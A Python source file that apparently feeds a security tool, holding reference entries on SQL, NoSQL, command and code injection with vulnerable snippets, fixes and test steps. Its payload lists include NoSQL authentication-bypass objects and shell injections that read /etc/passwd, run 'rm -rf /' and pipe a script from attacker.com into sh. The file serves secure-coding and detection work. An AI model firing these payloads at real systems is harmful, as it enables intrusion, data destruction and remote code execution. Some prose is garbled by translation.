"""
Knowledge of injection vulnerabilities
"""

from ..base import KnowledgeDocument, KnowledgeCategory


SQL_INJECTION = KnowledgeDocument(
    id="vuln_sql_injection",
    title="SQL Injection",
    category=KnowledgeCategory.VULNERABILITY,
    tags=["sql", "injection", "database", "input-validation", "sqli"],
    severity="critical",
    cwe_ids=["CWE-89"],
    owasp_ids=["A03:2021"],
    content="""
SQLInjection is a code injection technique in which an attacker inserts maliciousSQLcode to manipulate the database.

## danger mode

### Python
```python
# danger - String concatenation
query = "SELECT * FROM users WHERE id = " + user_id
cursor.execute(f"SELECT * FROM users WHERE name = '{name}'")
query = "SELECT * FROM users WHERE id = %s" % user_id

# danger - ORMoriginal query
User.objects.raw(f"SELECT * FROM users WHERE name = '{name}'")
db.execute(text(f"SELECT * FROM users WHERE id = {user_id}"))
```

### JavaScript/Node.js
```javascript
// danger
const query = `SELECT * FROM users WHERE id = ${userId}`;
connection.query("SELECT * FROM users WHERE name = '" + name + "'");
```

### Java
```java
// danger
String query = "SELECT * FROM users WHERE id = " + userId;
Statement stmt = conn.createStatement();
stmt.executeQuery(query);
```

## Detect keywords
- execute, query, raw, cursor
- SELECT, INSERT, UPDATE, DELETE
- String concatenation (+, f-string, format, %)
- WHERE, AND, OR followed by variables

## safety practices
1. Use parameterized queries/prepared statements
2. UseORMFrame securityAPI
3. Input validation and type checking
4. principle of least privilege
5. Use stored procedures

## Fix example
```python
# safe - Parameterized query
cursor.execute("SELECT * FROM users WHERE id = %s", (user_id,))

# safe - ORM
User.objects.filter(id=user_id)

# safe - SQLAlchemy
db.query(User).filter(User.id == user_id)
```

## Verification method
1. Try single quotes ' trigger syntax error
2. Use OR 1=1 Vulnerability: The server requests user control
3. Use SLEEP() Test time blind injection
4. Check whether the error message leaks database information
""",
)


NOSQL_INJECTION = KnowledgeDocument(
    id="vuln_nosql_injection",
    title="NoSQL Injection",
    category=KnowledgeCategory.VULNERABILITY,
    tags=["nosql", "mongodb", "injection", "database"],
    severity="high",
    cwe_ids=["CWE-943"],
    owasp_ids=["A03:2021"],
    content="""
NoSQLInjection forMongoDBWaitNoSQLDatabase, by manipulating query objects to bypass authentication or extract data.

## danger mode

### MongoDB (Python)
```python
# danger - Build queries directly from user input
db.users.find({"username": username, "password": password})
# An attacker can pass in {"$ne": ""} Bypass authentication

# danger - $whereOperator
db.users.find({"$where": f"this.name == '{name}'"})
```

### MongoDB (Node.js)
```javascript
// danger
db.collection('users').find({username: req.body.username});
// An attacker can pass in {$gt: ""} or {$ne: null}
```

## Attack payload example
```json
// Bypass authentication
{"username": {"$ne": ""}, "password": {"$ne": ""}}
{"username": {"$gt": ""}, "password": {"$gt": ""}}

// Regular injection
{"username": {"$regex": "^admin"}}
```

## safety practices
1. Validate input type (make sure it's a string and not an object)
2. Use whitelist verification
3. avoid using$whereOperator
4. UsemongooseWaitODMtype verification

## Fix example
```python
# safe - Type verification
if not isinstance(username, str):
    raise ValueError("Invalid username type")
db.users.find({"username": str(username)})
```
""",
)


COMMAND_INJECTION = KnowledgeDocument(
    id="vuln_command_injection",
    title="Command Injection",
    category=KnowledgeCategory.VULNERABILITY,
    tags=["command", "injection", "shell", "os", "system", "rce"],
    severity="critical",
    cwe_ids=["CWE-78"],
    owasp_ids=["A03:2021"],
    content="""
Command injection allows an attacker to execute arbitrary commands on the host operating system, potentially leading to complete system control.

## danger mode

### Python
```python
# danger
os.system("ping " + user_input)
os.popen("ls " + directory)
subprocess.call("ls " + directory, shell=True)
subprocess.Popen(cmd, shell=True)
commands.getoutput("cat " + filename)

# danger - eval/exec
eval(user_input)
exec(user_code)
```

### Node.js
```javascript
// danger
exec("ls " + userInput);
execSync(`cat ${filename}`);
spawn("sh", ["-c", userCommand]);
```

### PHP
```php
// danger
system("ping " . $ip);
exec("cat " . $file);
shell_exec($cmd);
passthru($command);
```

## Attack payload
```bash
; ls -la
| cat /etc/passwd
`whoami`
$(id)
&& rm -rf /
|| curl attacker.com/shell.sh | sh
```

## safety practices
1. avoid usingshell=True
2. Use parameter lists instead of strings
3. Input verification and whitelisting
4. Use safe alternativesAPI
5. sandbox execution

## Fix example
```python
# safe - Parameter list
subprocess.run(["ping", "-c", "4", validated_host], shell=False)

# safe - shlexescape
import shlex
subprocess.run(shlex.split(f"ping -c 4 {shlex.quote(host)}"))
```
""",
)


CODE_INJECTION = KnowledgeDocument(
    id="vuln_code_injection",
    title="Code Injection",
    category=KnowledgeCategory.VULNERABILITY,
    tags=["code", "injection", "eval", "exec", "rce"],
    severity="critical",
    cwe_ids=["CWE-94"],
    owasp_ids=["A03:2021"],
    content="""
Code injection allows an attacker to inject and execute arbitrary code, typically viaeval()Wait for dynamic execution functions.

## danger mode

### Python
```python
# danger
eval(user_input)
exec(user_code)
compile(user_code, '<string>', 'exec')

# danger - template injection
template = Template(user_input)
render_template_string(user_input)
```

### JavaScript
```javascript
// danger
eval(userInput);
new Function(userCode)();
setTimeout(userCode, 1000);
setInterval(userCode, 1000);
```

### PHP
```php
// danger
eval($code);
assert($code);
preg_replace('/e', $code, $input);  // PHP < 7
create_function('', $code);
```

## safety practices
1. neverevaluser input
2. UseASTparse insteadeval
3. Use a sandbox environment
4. Whitelist allowed operations

## Fix example
```python
# safe - Useast.literal_evalProcess data
import ast
data = ast.literal_eval(user_input)  # Only literals allowed

# safe - Usejsonparse
import json
data = json.loads(user_input)
```
""",
)
